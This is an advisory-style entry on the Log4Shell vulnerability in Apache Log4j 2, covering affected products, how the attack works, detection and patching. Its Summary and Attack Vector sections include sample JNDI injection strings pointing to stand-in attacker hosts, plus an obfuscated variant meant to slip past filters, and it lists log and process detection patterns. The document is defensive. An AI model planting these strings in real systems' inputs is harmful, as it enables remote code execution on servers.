# CVE-2021-44228 — Log4Shell

**CVSS:** 10.0 | **Severity:** Critical | **Disclosed:** 2021-12-09

## Summary
Log4Shell is a remote code execution vulnerability in Apache Log4j 2, versions 2.0-beta9 through 2.14.1. The flaw exists in the JNDI lookup feature, which does not adequately restrict the protocols and destinations that can be resolved. An unauthenticated attacker can exploit this by sending a crafted log message containing a JNDI reference (e.g., `${jndi:ldap://attacker.com/payload}`), causing the vulnerable server to fetch and execute arbitrary code from an attacker-controlled server.

## Affected Products
- Apache Log4j 2.0-beta9 through 2.14.1 (the older branches are fixed in 2.12.2 for Java 7 and 2.3.1 for Java 6)
- Any Java application or framework embedding Log4j 2 (e.g., Apache Struts, Solr, Druid, Flink)
- VMware vCenter, Horizon, NSX
- Some Cisco products that embed Log4j 2 (e.g., Identity Services Engine, Webex Meetings Server)
- Elastic Logstash (pre-6.8.21 / pre-7.16.1)

## Attack Vector
The attacker injects a JNDI lookup string such as `${jndi:ldap://evil.com/a}` into any input field that gets logged — HTTP headers (User-Agent, X-Forwarded-For), form fields, API parameters, or chat messages. When Log4j processes the log entry, it resolves the JNDI reference, connects to the attacker's LDAP or RMI server, downloads a malicious Java class, and executes it in the context of the application. Obfuscation variants such as `${${lower:j}ndi:ldap://...}` bypass naive string filters.

## Detection
- Search logs for patterns: `${jndi:`, `${lower:`, `${upper:`, `${env:` in HTTP request fields
- Network signatures: outbound LDAP (port 389/636) or RMI (port 1099) connections from application servers to unexpected destinations
- EDR indicators: `java.exe` or application process spawning `cmd.exe`, `powershell.exe`, `bash`, or `curl`/`wget`
- Use a scanning tool such as [log4j-scan (github.com)](https://github.com/fullhunt/log4j-scan) to identify vulnerable instances

## Remediation
- **Patch:** Upgrade to Log4j 2.17.1 or later (2.15.0 was the first fix for this CVE; 2.16.0 closed CVE-2021-45046, 2.17.0 the DoS CVE-2021-45105, and 2.17.1 the JDBC Appender flaw CVE-2021-44832)
- **Workaround:** Remove the JndiLookup class from the classpath: `zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class`. The JVM flag `-Dlog4j2.formatMsgNoLookups=true` is not enough: Apache withdrew that advice because it leaves some attack paths open

## MITRE ATT&CK
- T1190 — Exploit Public-Facing Application
- T1059 — Command and Scripting Interpreter (post-exploitation)
- T1105 — Ingress Tool Transfer
- T1071.001 — Application Layer Protocol: Web Protocols

## References
- [CVE-2021-44228 (nvd.nist.gov)](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)
- [security (logging.apache.org)](https://logging.apache.org/security.html)
- [AA21-356A (cisa.gov)](https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a)
